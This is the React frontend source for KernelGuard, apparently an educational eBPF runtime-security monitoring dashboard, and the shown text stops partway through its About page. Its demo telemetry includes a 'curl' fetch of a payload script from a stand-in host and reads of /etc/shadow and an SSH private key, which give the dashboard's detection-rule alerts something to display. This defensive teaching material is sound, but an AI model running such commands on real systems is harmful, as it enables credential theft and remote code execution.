import { useCallback, useEffect, useMemo, useState } from "react";
import {
  BrowserRouter,
  NavLink,
  Route,
  Routes,
  useLocation,
  useNavigate,
  useParams
} from "react-router-dom";

import {
  Activity,
  AlertTriangle,
  ShieldCheck,
  Terminal,
  FileWarning,
  RefreshCw,
  Server,
  CheckCircle2,
  LayoutDashboard,
  BarChart3,
  Bell,
  Settings as SettingsIcon,
  Info,
  Search,
  Download,
  ChevronRight,
  ArrowLeft,
  Clock3,
  Cpu,
  Network,
  Folder,
  Play,
  Eye,
  Filter,
  ExternalLink,
  Zap,
  CircleDot
} from "lucide-react";

const API = (
  import.meta.env.VITE_API_URL || "http://localhost:8000"
).replace(/\/$/, "");

const DEMO_EVENTS = [
  {
    id: 101,
    timestamp: new Date().toISOString(),
    event_type: "process_exec",
    pid: 7321,
    ppid: 1,
    uid: 1000,
    comm: "bash",
    details: "bash -c suspicious-script.sh",
    source: "simulator"
  },
  {
    id: 100,
    timestamp: new Date(Date.now() - 35000).toISOString(),
    event_type: "network_connect",
    pid: 7280,
    ppid: 1,
    uid: 1000,
    comm: "python3",
    details: "Outbound connection attempt to 203.0.113.10:443",
    source: "simulator"
  },
  {
    id: 99,
    timestamp: new Date(Date.now() - 68000).toISOString(),
    event_type: "file_open",
    pid: 7321,
    ppid: 1,
    uid: 1000,
    comm: "cat",
    details: "/etc/shadow",
    source: "simulator"
  },
  {
    id: 98,
    timestamp: new Date(Date.now() - 102000).toISOString(),
    event_type: "process_exec",
    pid: 7250,
    ppid: 1,
    uid: 1000,
    comm: "python3",
    details: "python3 worker.py",
    source: "simulator"
  },
  {
    id: 97,
    timestamp: new Date(Date.now() - 145000).toISOString(),
    event_type: "file_open",
    pid: 7190,
    ppid: 1,
    uid: 1000,
    comm: "ssh",
    details: "/home/demo/.ssh/id_rsa",
    source: "simulator"
  },
  {
    id: 96,
    timestamp: new Date(Date.now() - 190000).toISOString(),
    event_type: "process_exec",
    pid: 7160,
    ppid: 1,
    uid: 1000,
    comm: "curl",
    details: "curl https://example.invalid/payload.sh",
    source: "simulator"
  }
];

const DEMO_ALERTS = [
  {
    id: 501,
    event_id: 99,
    timestamp: new Date().toISOString(),
    severity: "high",
    rule_name: "Sensitive File Access",
    description:
      "A process accessed a sensitive system file path. Verify whether this activity is expected.",
    status: "open"
  },
  {
    id: 500,
    event_id: 96,
    timestamp: new Date(Date.now() - 80000).toISOString(),
    severity: "medium",
    rule_name: "Suspicious Command Pattern",
    description:
      "Command contains a download utility indicator; investigate process context.",
    status: "open"
  }
];

const fmt = (v) => (v ? new Date(v).toLocaleString() : "—");
const time = (v) => (v ? new Date(v).toLocaleTimeString() : "—");

function AppShell() {
  const [online, setOnline] = useState(false);
  const [lastUpdated, setLastUpdated] = useState(new Date());
  const [alertsCount] = useState(3);
  const [refreshTick, setRefreshTick] = useState(0);

  const location = useLocation();

  const refresh = () => setRefreshTick((x) => x + 1);

  useEffect(() => {
    fetch(`${API}/health`)
      .then((r) => {
        if (!r.ok) throw Error();
        return r.json();
      })
      .then(() => setOnline(true))
      .catch(() => setOnline(false));
  }, [refreshTick]);

  useEffect(() => {
    const t = setInterval(() => setLastUpdated(new Date()), 1000);
    return () => clearInterval(t);
  }, []);

  return (
    <div className="app-shell">
      <aside className="sidebar">
        <NavLink to="/" className="brand">
          <span className="brand-mark">
            <ShieldCheck />
          </span>

          <span>
            <b>
              Kernel<span>Guard</span>
            </b>
            <small>eBPF-POWERED RUNTIME SECURITY</small>
          </span>
        </NavLink>

        <div className="side-label">WORKSPACE</div>

        <nav className="side-nav">
          <NavItem to="/" icon={<LayoutDashboard />} label="Dashboard" end />
          <NavItem to="/events" icon={<Activity />} label="Events" />
          <NavItem to="/analytics" icon={<BarChart3 />} label="Analytics" />
          <NavItem
            to="/alerts"
            icon={<Bell />}
            label="Alerts"
            count={alertsCount}
          />
        </nav>

        <div className="side-label side-label-lower">SYSTEM</div>

        <nav className="side-nav">
          <NavItem
            to="/settings"
            icon={<SettingsIcon />}
            label="Settings"
          />
          <NavItem to="/about" icon={<Info />} label="About" />
        </nav>

        <div className="sidebar-bottom">
          <div className="system-card">
            <div className="system-card-title">SYSTEM STATUS</div>

            <div className="status-line">
              <i className={online ? "pulse" : "pulse offline"} />
              <b>{online ? "API Connected" : "Preview Mode"}</b>
            </div>

            <small>Last checked {time(lastUpdated)}</small>
          </div>

          <div className="version">KERNELGUARD v1.1.0</div>
        </div>
      </aside>

      <main className="main-area">
        <header className="topbar">
          <div className="live-label">
            <i className={online ? "pulse" : "pulse offline"} />
            <b>{online ? "Live Monitoring" : "Demo / Preview"}</b>
            <span className="top-divider" />
            Runtime Security Platform
          </div>

          <div className="top-actions">
            <span className="connection">
              <CircleDot size={13} />
              {online ? "Connected" : "Not connected"}
            </span>

            <button
              className="icon-button"
              title="Refresh connection"
              onClick={refresh}
            >
              <RefreshCw size={16} />
            </button>

            <div className="user-chip">
              <span>JK</span>
              <b>Project Admin</b>
            </div>
          </div>
        </header>

        <Routes>
          <Route
            path="/"
            element={<DashboardPage onNavigate={refresh} />}
          />

          <Route path="/events" element={<EventsPage />} />

          <Route
            path="/events/:eventId"
            element={<EventDetailPage />}
          />

          <Route path="/analytics" element={<AnalyticsPage />} />

          <Route path="/alerts" element={<AlertsPage />} />

          <Route path="/settings" element={<SettingsPage />} />

          <Route path="/about" element={<AboutPage />} />

          <Route path="*" element={<NotFound />} />
        </Routes>
      </main>
    </div>
  );
}

function NavItem({ to, icon, label, count, end }) {
  return (
    <NavLink
      to={to}
      end={end}
      className={({ isActive }) =>
        `nav-item ${isActive ? "active" : ""}`
      }
    >
      {icon}
      <span>{label}</span>
      {count > 0 && <em>{count}</em>}
    </NavLink>
  );
}

function PageHeading({
  eyebrow,
  title,
  description,
  icon,
  children
}) {
  return (
    <div className="page-heading">
      <div className="heading-left">
        <div className="heading-icon">{icon}</div>

        <div>
          <div className="eyebrow">{eyebrow}</div>
          <h1>{title}</h1>
          <p>{description}</p>
        </div>
      </div>

      <div className="heading-actions">{children}</div>
    </div>
  );
}

function MetricCard({
  icon,
  label,
  value,
  caption,
  accent = "cyan"
}) {
  return (
    <div className={`metric-card ${accent}`}>
      <div className="metric-top">
        <span>{icon}</span>
        <small>{caption}</small>
      </div>

      <label>{label}</label>

      <strong>{Number(value || 0).toLocaleString()}</strong>

      <div className="metric-foot">
        <i />
        Updated from telemetry
      </div>
    </div>
  );
}

function Panel({ title, eyebrow, action, children }) {
  return (
    <section className="panel">
      <div className="panel-heading">
        <div>
          <div className="eyebrow">{eyebrow}</div>
          <h2>{title}</h2>
        </div>

        {action}
      </div>

      {children}
    </section>
  );
}

function Empty({ children = "No records found." }) {
  return (
    <div className="empty-state">
      <Server size={22} />
      <span>{children}</span>
    </div>
  );
}

function Severity({ value }) {
  return (
    <span className={`severity ${String(value || "info").toLowerCase()}`}>
      {value || "info"}
    </span>
  );
}

function useLiveData() {
  const [data, setData] = useState({
    stats: {},
    events: DEMO_EVENTS,
    alerts: DEMO_ALERTS,
    online: false,
    error: ""
  });

  const load = useCallback(async () => {
    try {
      const responses = await Promise.all([
        fetch(`${API}/api/v1/stats`),
        fetch(`${API}/api/v1/events?limit=100`),
        fetch(`${API}/api/v1/alerts?limit=100`)
      ]);

      if (responses.some((r) => !r.ok)) {
        throw Error("API request failed");
      }

      const [stats, events, alerts] = await Promise.all(
        responses.map((r) => r.json())
      );

      setData({
        stats,
        events,
        alerts,
        online: true,
        error: ""
      });
    } catch (e) {
      const demoEnabled =
        localStorage.getItem("kg-demo") !== "false";

      setData((d) => ({
        ...d,
        online: false,
        error: demoEnabled
          ? "Backend unavailable. Showing clearly labelled sample data."
          : "Backend unavailable. Demo fallback is disabled.",
        events: demoEnabled ? DEMO_EVENTS : [],
        alerts: demoEnabled ? DEMO_ALERTS : []
      }));
    }
  }, []);

  useEffect(() => {
    load();

    const seconds = Number(
      localStorage.getItem("kg-refresh") || 10
    );

    const t = setInterval(
      load,
      Math.max(5, seconds) * 1000
    );

    return () => clearInterval(t);
  }, [load]);

  return { ...data, reload: load };
}

function DashboardPage() {
  const { stats, events, alerts, online, error } = useLiveData();

  const navigate = useNavigate();

  const typeCounts = stats.events_by_type || [];

  const max = Math.max(
    1,
    ...typeCounts.map((x) => x.count)
  );

  return (
    <div className="page-content">
      <PageHeading
        eyebrow="SECURITY CENTER / OVERVIEW"
        title="Security Dashboard"
        description="Real-time visibility into kernel activity and runtime threats."
        icon={<ShieldCheck />}
      >
        <button
          className="button-secondary"
          onClick={() => navigate("/events")}
        >
          <Activity size={15} />
          View events
        </button>

        <button
          className="button-primary"
          onClick={() => navigate("/analytics")}
        >
          <BarChart3 size={15} />
          Analytics
        </button>
      </PageHeading>

      {error && (
        <div className="notice">
          <AlertTriangle size={16} />
          {error}
        </div>
      )}

      <div className="metric-grid">
        <MetricCard
          icon={<Activity />}
          label="Total Events"
          value={online ? stats.total_events : events.length}
          caption="All telemetry"
        />

        <MetricCard
          icon={<AlertTriangle />}
          label="Total Alerts"
          value={online ? stats.total_alerts : alerts.length}
          caption="Detected signals"
          accent="purple"
        />

        <MetricCard
          icon={<Zap />}
          label="High Severity"
          value={
            online
              ? stats.high_severity_alerts
              : alerts.filter((a) => a.severity === "high").length
          }
          caption="Needs attention"
          accent="red"
        />

        <MetricCard
          icon={<ShieldCheck />}
          label="Open Alerts"
          value={
            online
              ? stats.open_alerts
              : alerts.filter((a) => a.status === "open").length
          }
          caption="Awaiting review"
          accent="amber"
        />
      </div>

      <div className="dashboard-grid">
        <Panel
          title="Event Distribution"
          eyebrow="TELEMETRY BREAKDOWN"
          action={
            <NavLink className="text-link" to="/analytics">
              Full analytics <ChevronRight size={14} />
            </NavLink>
          }
        >
          {typeCounts.length ? (
            typeCounts.map((x) => (
              <div className="bar-row" key={x.event_type}>
                <div>
                  <span>{eventLabel(x.event_type)}</span>
                  <b>{x.count}</b>
                </div>

                <div className="bar-track">
                  <i
                    style={{
                      width: `${Math.max(
                        3,
                        (x.count / max) * 100
                      )}%`
                    }}
                  />
                </div>
              </div>
            ))
          ) : (
            <>
              <div className="bar-row">
                <div>
                  <span>Process execution</span>
                  <b>
                    {
                      events.filter(
                        (e) => e.event_type === "process_exec"
                      ).length
                    }
                  </b>
                </div>

                <div className="bar-track">
                  <i style={{ width: "72%" }} />
                </div>
              </div>

              <div className="bar-row">
                <div>
                  <span>File access</span>
                  <b>
                    {
                      events.filter(
                        (e) => e.event_type === "file_open"
                      ).length
                    }
                  </b>
                </div>

                <div className="bar-track">
                  <i style={{ width: "48%" }} />
                </div>
              </div>
            </>
          )}
        </Panel>

        <Panel
          title="System Monitor"
          eyebrow="COLLECTOR STATUS"
        >
          <div className="monitor-status">
            <span className={`monitor-orb ${online ? "" : "offline"}`}>
              <ShieldCheck />
            </span>

            <div>
              <b>
                {online
                  ? "API is responding"
                  : "Waiting for backend"}
              </b>

              <small>
                {online
                  ? "Telemetry endpoint reachable"
                  : "Start FastAPI and the event simulator"}
              </small>
            </div>
          </div>

          <div className="monitor-meta">
            <div>
              <span>Data source</span>
              <b>{online ? "FastAPI / SQLite" : "Demo preview"}</b>
            </div>

            <div>
              <span>Refresh interval</span>
              <b>10 seconds</b>
            </div>

            <div>
              <span>Collector</span>
              <b>Linux eBPF / Simulator</b>
            </div>
          </div>
        </Panel>
      </div>

      <Panel
        title="Recent Security Alerts"
        eyebrow="THREAT INTELLIGENCE"
        action={
          <NavLink className="text-link" to="/alerts">
            View all alerts <ChevronRight size={14} />
          </NavLink>
        }
      >
        {alerts.length ? (
          <div className="alert-list">
            {alerts.slice(0, 5).map((a) => (
              <div className="alert-row" key={a.id}>
                <span className="alert-symbol">
                  <AlertTriangle size={17} />
                </span>

                <div className="alert-copy">
                  <b>{a.rule_name}</b>
                  <p>{a.description}</p>
                  <small>
                    {fmt(a.timestamp)} · Event #{a.event_id}
                  </small>
                </div>

                <Severity value={a.severity} />

                <button
                  className="row-open"
                  onClick={() => navigate("/alerts")}
                >
                  Review <ChevronRight size={14} />
                </button>
              </div>
            ))}
          </div>
        ) : (
          <Empty>No security alerts have been generated yet.</Empty>
        )}
      </Panel>

      <Panel
        title="Latest Runtime Events"
        eyebrow="LIVE TELEMETRY"
        action={
          <NavLink className="text-link" to="/events">
            Open event explorer <ChevronRight size={14} />
          </NavLink>
        }
      >
        <EventTable
          events={events.slice(0, 5)}
          onSelect={(id) => navigate(`/events/${id}`)}
        />
      </Panel>
    </div>
  );
}

function eventLabel(v) {
  return (
    {
      process_exec: "Process execution",
      file_open: "File access",
      network_connect: "Network connection",
      other: "Other"
    }[v] || v
  );
}

function EventTable({ events, onSelect }) {
  return (
    <div className="table-wrap">
      <table>
        <thead>
          <tr>
            <th>TIME</th>
            <th>TYPE</th>
            <th>PROCESS</th>
            <th>PID</th>
            <th>DETAILS</th>
            <th>SOURCE</th>
            <th />
          </tr>
        </thead>

        <tbody>
          {events.map((e) => (
            <tr
              className="clickable-row"
              key={e.id}
              onClick={() => onSelect(e.id)}
            >
              <td className="mono">{time(e.timestamp)}</td>
              <td>
                <EventType value={e.event_type} />
              </td>
              <td className="strong">{e.comm}</td>
              <td className="mono">{e.pid}</td>
              <td className="truncate">{e.details}</td>
              <td>{e.source}</td>
              <td>
                <ChevronRight size={15} />
              </td>
            </tr>
          ))}
        </tbody>
      </table>

      {!events.length && (
        <Empty>
          No events available. Start the simulator to generate telemetry.
        </Empty>
      )}
    </div>
  );
}

function EventType({ value }) {
  const Icon =
    value === "file_open"
      ? Folder
      : value === "network_connect"
        ? Network
        : value === "process_exec"
          ? Play
          : Activity;

  return (
    <span className={`event-type ${value}`}>
      <Icon size={14} />
      {eventLabel(value)}
    </span>
  );
}

function EventsPage() {
  const { events, online, error } = useLiveData();

  const [query, setQuery] = useState("");
  const [type, setType] = useState("all");
  const [page, setPage] = useState(1);

  const navigate = useNavigate();

  const perPage = 12;

  const filtered = useMemo(
    () =>
      events.filter(
        (e) =>
          (type === "all" || e.event_type === type) &&
          `${e.comm} ${e.details} ${e.pid}`
            .toLowerCase()
            .includes(query.toLowerCase())
      ),
    [events, type, query]
  );

  const pages = Math.max(
    1,
    Math.ceil(filtered.length / perPage)
  );

  const visible = filtered.slice(
    (page - 1) * perPage,
    page * perPage
  );

  return (
    <div className="page-content">
      <PageHeading
        eyebrow="TELEMETRY / EVENT EXPLORER"
        title="Runtime Events"
        description="Search, filter and inspect individual kernel events."
        icon={<Activity />}
      >
        <button
          className="button-secondary"
          onClick={() => downloadCSV(filtered)}
        >
          <Download size={15} />
          Export CSV
        </button>
      </PageHeading>

      {error && (
        <div className="notice">
          <AlertTriangle size={16} />
          {error}
        </div>
      )}

      <div className="filter-toolbar">
        <div className="search-box">
          <Search size={16} />

          <input
            value={query}
            onChange={(e) => {
              setQuery(e.target.value);
              setPage(1);
            }}
            placeholder="Search process, PID or details..."
          />
        </div>

        <div className="select-box">
          <Filter size={15} />

          <select
            value={type}
            onChange={(e) => {
              setType(e.target.value);
              setPage(1);
            }}
          >
            <option value="all">All event types</option>
            <option value="process_exec">Process execution</option>
            <option value="file_open">File access</option>
            <option value="network_connect">Network connection</option>
            <option value="other">Other</option>
          </select>
        </div>

        <span className="result-count">
          {filtered.length} events · {online ? "Live API" : "Sample data"}
        </span>
      </div>

      <Panel title="Event Stream" eyebrow="ALL CAPTURED EVENTS">
        <EventTable
          events={visible}
          onSelect={(id) => navigate(`/events/${id}`)}
        />

        <div className="pagination">
          <span>
            Showing{" "}
            {filtered.length ? (page - 1) * perPage + 1 : 0}
            –{Math.min(page * perPage, filtered.length)} of{" "}
            {filtered.length}
          </span>

          <div>
            <button
              disabled={page === 1}
              onClick={() => setPage((p) => p - 1)}
            >
              Previous
            </button>

            <b>
              {page} / {pages}
            </b>

            <button
              disabled={page === pages}
              onClick={() => setPage((p) => p + 1)}
            >
              Next
            </button>
          </div>
        </div>
      </Panel>
    </div>
  );
}

function EventDetailPage() {
  const { eventId } = useParams();
  const navigate = useNavigate();

  const [record, setRecord] = useState(null);
  const [error, setError] = useState("");
  const [loading, setLoading] = useState(true);

  const load = useCallback(async () => {
    try {
      const r = await fetch(`${API}/api/v1/events/${eventId}`);

      if (!r.ok) {
        throw Error(
          r.status === 404
            ? "Event not found"
            : "Unable to load event"
        );
      }

      setRecord(await r.json());
      setError("");
    } catch (e) {
      const demo = DEMO_EVENTS.find(
        (x) => String(x.id) === eventId
      );

      if (demo) {
        setRecord({
          event: demo,
          related_events: DEMO_EVENTS.filter(
            (x) => x.pid === demo.pid && x.id !== demo.id
          ),
          alerts: DEMO_ALERTS.filter(
            (x) => x.event_id === demo.id
          )
        });
      } else {
        setRecord(null);
        setError(
          e.message +
            " (API detail endpoint must be available for real records)."
        );
      }
    } finally {
      setLoading(false);
    }
  }, [eventId]);

  useEffect(() => {
    load();

    const t = setInterval(load, 10000);

    return () => clearInterval(t);
  }, [load]);

  const e = record?.event;

  return (
    <div className="page-content">
      <PageHeading
        eyebrow="TELEMETRY / EVENT DETAILS"
        title="Event Investigation"
        description={`Inspect event #${eventId} and its process context.`}
        icon={<FileWarning />}
      >
        <button
          className="button-secondary"
          onClick={() => navigate("/events")}
        >
          <ArrowLeft size={15} />
          Back to events
        </button>
      </PageHeading>

      {loading ? (
        <div className="panel loading">Loading event details…</div>
      ) : error && !e ? (
        <div className="notice">
          <AlertTriangle size={16} />
          {error}
        </div>
      ) : (
        e && (
          <>
            <div className="detail-banner">
              <div className="detail-banner-icon">
                <ShieldCheck />
              </div>

              <div>
                <span className="eyebrow">
                  EVENT #{e.id} · {e.source}
                </span>

                <h2>{eventLabel(e.event_type)}</h2>
                <p>{e.details}</p>
              </div>

              <span className="detail-live">
                <i />
                {record.alerts?.length
                  ? "Alert generated"
                  : "Event recorded"}
              </span>
            </div>

            <div className="detail-grid">
              <Panel
                title="Event Metadata"
                eyebrow="EVENT INFORMATION"
              >
                <InfoRow
                  label="Timestamp"
                  value={fmt(e.timestamp)}
                  icon={<Clock3 />}
                />

                <InfoRow
                  label="Event type"
                  value={eventLabel(e.event_type)}
                  icon={<Activity />}
                />

                <InfoRow
                  label="Process name"
                  value={e.comm}
                  icon={<Terminal />}
                />

                <InfoRow
                  label="Process ID (PID)"
                  value={e.pid}
                  icon={<Cpu />}
                />

                <InfoRow
                  label="Parent PID"
                  value={e.ppid}
                  icon={<Cpu />}
                />

                <InfoRow
                  label="User ID (UID)"
                  value={e.uid}
                  icon={<ShieldCheck />}
                />

                <InfoRow
                  label="Collector source"
                  value={e.source}
                  icon={<Server />}
                />
              </Panel>

              <Panel
                title="Detection Results"
                eyebrow="RULE ENGINE"
              >
                {record.alerts?.length ? (
                  record.alerts.map((a) => (
                    <div className="detection-card" key={a.id}>
                      <div>
                        <b>{a.rule_name}</b>
                        <Severity value={a.severity} />
                      </div>

                      <p>{a.description}</p>
                      <small>Status: {a.status}</small>
                    </div>
                  ))
                ) : (
                  <Empty>
                    No alert was generated for this event by the current
                    detection rules.
                  </Empty>
                )}
              </Panel>
            </div>

            <Panel
              title="Related Process Events"
              eyebrow="PROCESS CONTEXT"
            >
              {record.related_events?.length ? (
                <EventTable
                  events={record.related_events}
                  onSelect={(id) => navigate(`/events/${id}`)}
                />
              ) : (
                <Empty>
                  No related events with the same PID were found.
                </Empty>
              )}
            </Panel>
          </>
        )
      )}
    </div>
  );
}

function InfoRow({ label, value, icon }) {
  return (
    <div className="info-row">
      <span>
        {icon}
        {label}
      </span>

      <b>{String(value ?? "—")}</b>
    </div>
  );
}

function AnalyticsPage() {
  const [data, setData] = useState(null);
  const [online, setOnline] = useState(false);
  const [error, setError] = useState("");

  const load = useCallback(async () => {
    try {
      const r = await fetch(`${API}/api/v1/analytics`);

      if (!r.ok) throw Error();

      setData(await r.json());
      setOnline(true);
      setError("");
    } catch {
      setOnline(false);

      setError(
        "Analytics API unavailable. Start the updated backend to see live aggregates."
      );

      setData({
        events_by_type: [
          { name: "process_exec", value: 42 },
          { name: "file_open", value: 25 },
          { name: "network_connect", value: 18 }
        ],
        alerts_by_severity: [
          { name: "high", value: 7 },
          { name: "medium", value: 12 },
          { name: "low", value: 5 }
        ],
        events_by_hour: [],
        events_by_day: [],
        total_events: 85,
        total_alerts: 24,
        open_alerts: 9
      });
    }
  }, []);

  useEffect(() => {
    load();

    const t = setInterval(load, 10000);

    return () => clearInterval(t);
  }, [load]);

  const maxType = Math.max(
    1,
    ...(data?.events_by_type || []).map((x) => x.value)
  );

  const maxSev = Math.max(
    1,
    ...(data?.alerts_by_severity || []).map((x) => x.value)
  );

  return (
    <div className="page-content">
      <PageHeading
        eyebrow="SECURITY INTELLIGENCE / REPORTS"
        title="Security Analytics"
        description="Understand event patterns, alert severity and runtime activity."
        icon={<BarChart3 />}
      >
        <span className="live-chip">
          {online ? "● Live aggregates" : "● Preview analytics"}
        </span>
      </PageHeading>

      {error && (
        <div className="notice">
          <AlertTriangle size={16} />
          {error}
        </div>
      )}

      <div className="metric-grid three">
        <MetricCard
          icon={<Activity />}
          label="Events collected"
          value={data?.total_events}
          caption="Lifetime count"
        />

        <MetricCard
          icon={<AlertTriangle />}
          label="Alerts generated"
          value={data?.total_alerts}
          caption="Lifetime count"
          accent="purple"
        />

        <MetricCard
          icon={<Bell />}
          label="Open investigations"
          value={data?.open_alerts}
          caption="Current queue"
          accent="red"
        />
      </div>

      <div className="analytics-grid">
        <Panel
          title="Events by Category"
          eyebrow="EVENT DISTRIBUTION"
        >
          {(data?.events_by_type || []).length ? (
            data.events_by_type.map((x) => (
              <div className="bar-row large" key={x.name}>
                <div>
                  <span>{eventLabel(x.name)}</span>
                  <b>{x.value}</b>
                </div>

                <div className="bar-track">
                  <i
                    style={{
                      width: `${(x.value / maxType) * 100}%`
                    }}
                  />
                </div>
              </div>
            ))
          ) : (
            <Empty>No event category data yet.</Empty>
          )}
        </Panel>

        <Panel
          title="Alerts by Severity"
          eyebrow="RISK BREAKDOWN"
        >
          {(data?.alerts_by_severity || []).length ? (
            data.alerts_by_severity.map((x) => (
              <div className="bar-row large" key={x.name}>
                <div>
                  <span>
                    <Severity value={x.name} />
                  </span>
                  <b>{x.value}</b>
                </div>

                <div className={`bar-track ${x.name}`}>
                  <i
                    style={{
                      width: `${(x.value / maxSev) * 100}%`
                    }}
                  />
                </div>
              </div>
            ))
          ) : (
            <Empty>No alerts generated yet.</Empty>
          )}
        </Panel>
      </div>

      <Panel
        title="Hourly Event Activity"
        eyebrow="LAST 24 HOURS"
      >
        <div className="hour-chart">
          {(data?.events_by_hour || []).length ? (
            data.events_by_hour.map((x) => (
              <div className="hour-col" key={x.hour}>
                <i
                  style={{
                    height: `${
                      Math.max(
                        4,
                        (x.count /
                          Math.max(
                            1,
                            ...data.events_by_hour.map(
                              (y) => y.count
                            )
                          )) *
                          100
                      )
                    }%`
                  }}
                />

                <small>{x.hour}</small>
              </div>
            ))
          ) : (
            <Empty>
              Hourly chart will populate when events are recorded in the
              last 24 hours.
            </Empty>
          )}
        </div>
      </Panel>
    </div>
  );
}

function AlertsPage() {
  const { alerts, online, error, reload } = useLiveData();

  const [severity, setSeverity] = useState("all");
  const [status, setStatus] = useState("all");
  const [busy, setBusy] = useState(null);

  const filtered = alerts.filter(
    (a) =>
      (severity === "all" || a.severity === severity) &&
      (status === "all" || a.status === status)
  );

  // FIXED: Correct backend URL and API-key header.
  async function acknowledge(id) {
    setBusy(id);

    try {
      let apiKey = sessionStorage.getItem("kg-api-key");

      if (!apiKey) {
        apiKey = window.prompt(
          "Enter the KernelGuard API key to acknowledge this alert:"
        );

        if (!apiKey) {
          throw new Error("API key is required.");
        }

        sessionStorage.setItem("kg-api-key", apiKey);
      }

      const response = await fetch(
        `${API}/api/v1/alerts/${id}/acknowledge`,
        {
          method: "PATCH",
          headers: {
            "X-API-Key": apiKey
          }
        }
      );

      const result = await response.json();

      if (!response.ok) {
        if (response.status === 401) {
          sessionStorage.removeItem("kg-api-key");
        }

        throw new Error(
          result.detail ||
            result.error ||
            "Acknowledgement failed"
        );
      }

      await reload();
    } catch (error) {
      alert(`Could not acknowledge alert: ${error.message}`);
    } finally {
      setBusy(null);
    }
  }

  return (
    <div className="page-content">
      <PageHeading
        eyebrow="THREAT INTELLIGENCE / RESPONSE"
        title="Security Alerts"
        description="Review detections, prioritize risk and acknowledge investigations."
        icon={<Bell />}
      >
        <button
          className="button-secondary"
          onClick={reload}
        >
          <RefreshCw size={15} />
          Refresh alerts
        </button>
      </PageHeading>

      {error && (
        <div className="notice">
          <AlertTriangle size={16} />
          {error}
        </div>
      )}

      <div className="metric-grid three">
        <MetricCard
          icon={<AlertTriangle />}
          label="All alerts"
          value={alerts.length}
          caption="Detection history"
          accent="purple"
        />

        <MetricCard
          icon={<Zap />}
          label="High severity"
          value={
            alerts.filter((a) => a.severity === "high").length
          }
          caption="Priority review"
          accent="red"
        />

        <MetricCard
          icon={<CheckCircle2 />}
          label="Acknowledged"
          value={
            alerts.filter((a) => a.status !== "open").length
          }
          caption="Reviewed"
          accent="cyan"
        />
      </div>

      <div className="filter-toolbar">
        <div className="select-box">
          <Filter size={15} />

          <select
            value={severity}
            onChange={(e) => setSeverity(e.target.value)}
          >
            <option value="all">All severities</option>
            <option value="high">High</option>
            <option value="medium">Medium</option>
            <option value="low">Low</option>
          </select>
        </div>

        <div className="select-box">
          <select
            value={status}
            onChange={(e) => setStatus(e.target.value)}
          >
            <option value="all">All statuses</option>
            <option value="open">Open</option>
            <option value="acknowledged">Acknowledged</option>
          </select>
        </div>

        <span className="result-count">
          {filtered.length} matching alerts
        </span>
      </div>

      <Panel
        title="Detection Queue"
        eyebrow="ALERT MANAGEMENT"
      >
        {filtered.length ? (
          <div className="alert-list">
            {filtered.map((a) => (
              <div className="alert-row" key={a.id}>
                <span className="alert-symbol">
                  <AlertTriangle size={17} />
                </span>

                <div className="alert-copy">
                  <b>{a.rule_name}</b>
                  <p>{a.description}</p>

                  <small>
                    {fmt(a.timestamp)} · Related event #{a.event_id}
                  </small>
                </div>

                <Severity value={a.severity} />

                {a.status === "open" && online ? (
                  <button
                    className="button-small"
                    disabled={busy === a.id}
                    onClick={() => acknowledge(a.id)}
                  >
                    {busy === a.id ? "Saving…" : "Acknowledge"}
                  </button>
                ) : (
                  <span className="ack-state">
                    <CheckCircle2 size={14} />
                    {a.status}
                  </span>
                )}
              </div>
            ))}
          </div>
        ) : (
          <Empty>No alerts match the selected filters.</Empty>
        )}
      </Panel>
    </div>
  );
}

function SettingsPage() {
  const [interval, setIntervalValue] = useState(
    localStorage.getItem("kg-refresh") || "10"
  );

  const [showDemo, setShowDemo] = useState(
    localStorage.getItem("kg-demo") !== "false"
  );

  function save() {
    localStorage.setItem("kg-refresh", interval);

    localStorage.setItem(
      "kg-demo",
      String(showDemo)
    );

    alert(
      "Preferences saved in this browser. Refresh interval applies to the default live views."
    );
  }

  return (
    <div className="page-content">
      <PageHeading
        eyebrow="CONFIGURATION / PREFERENCES"
        title="Settings"
        description="Configure local dashboard preferences and inspect service configuration."
        icon={<SettingsIcon />}
      />

      <div className="settings-grid">
        <Panel
          title="Dashboard Preferences"
          eyebrow="USER EXPERIENCE"
        >
          <div className="setting-row">
            <div>
              <b>Refresh interval</b>
              <small>
                How often live pages request updated data.
              </small>
            </div>

            <select
              value={interval}
              onChange={(e) => setIntervalValue(e.target.value)}
            >
              <option value="5">5 seconds</option>
              <option value="10">10 seconds</option>
              <option value="30">30 seconds</option>
              <option value="60">60 seconds</option>
            </select>
          </div>

          <div className="setting-row">
            <div>
              <b>Show demo fallback</b>
              <small>
                Display sample content if the backend is offline.
              </small>
            </div>

            <input
              type="checkbox"
              checked={showDemo}
              onChange={(e) => setShowDemo(e.target.checked)}
            />
          </div>

          <button
            className="button-primary"
            onClick={save}
          >
            Save preferences
          </button>
        </Panel>

        <Panel
          title="API Configuration"
          eyebrow="BACKEND CONNECTION"
        >
          <div className="config-item">
            <span>API base URL</span>
            <code>{API}</code>
          </div>

          <div className="config-item">
            <span>Health endpoint</span>
            <code>{API}/health</code>
          </div>

          <div className="config-item">
            <span>Events endpoint</span>
            <code>{API}/api/v1/events</code>
          </div>

          <div className="config-item">
            <span>Analytics endpoint</span>
            <code>{API}/api/v1/analytics</code>
          </div>

          <p className="help-text">
            Change VITE_API_URL in your frontend deployment environment
            variables to point to your deployed FastAPI service.
          </p>
        </Panel>
      </div>
    </div>
  );
}

function AboutPage() {
  return (
    <div className="page-content">
      <PageHeading
        eyebrow="PROJECT / INFORMATION"
        title="About KernelGuard"
        description="An educational runtime security monitoring sandbox powered by eBPF."
        icon={<Info />}
      />

      <div className="about-hero">
        <ShieldCheck size={48} />

        <div>
          <h2>KernelGuard</h2>
          <p>eBPF-Powered Runtime Security Sandbox</p>

          <span className="live-chip">
            Version 1.1.0 · Internship project prototype
          </span>
        </div>
      </div>

      <div className="analytics-grid">
        <Panel
          title="Technology Stack"
          eyebrow="UNDER THE HOOD"
        >
          {[
            ["Kernel telemetry", "Linux eBPF / BCC"],
            ["Backend API", "Python / FastAPI"],
            ["Storage", "SQLite"],
            ["Frontend", "React / Vite / React Router"],
            ["Deployment", "Vercel frontend + Render API"]
          ].map((x) => (
            <InfoRow
              key={x[0]}
              label={x[0]}
              value={x[1]}
              icon={<CheckCircle2 />}
            />
          ))}
        </Panel>

        <Panel
          title="Project Scope"
          eyebrow="CAPABILITIES"
        >
          <p className="body-copy">
            KernelGuard collects selected runtime events, evaluates
            simple explainable detection rules and presents telemetry
            for investigation. It is designed as a learning prototype,
            not a certified endpoint detection product or a production
            isolation boundary.
          </p>

          <div className="scope-tags">
            <span>Process execution</span>
            <span>File access</span>
            <span>Rule-based alerts</span>
            <span>Event analytics</span>
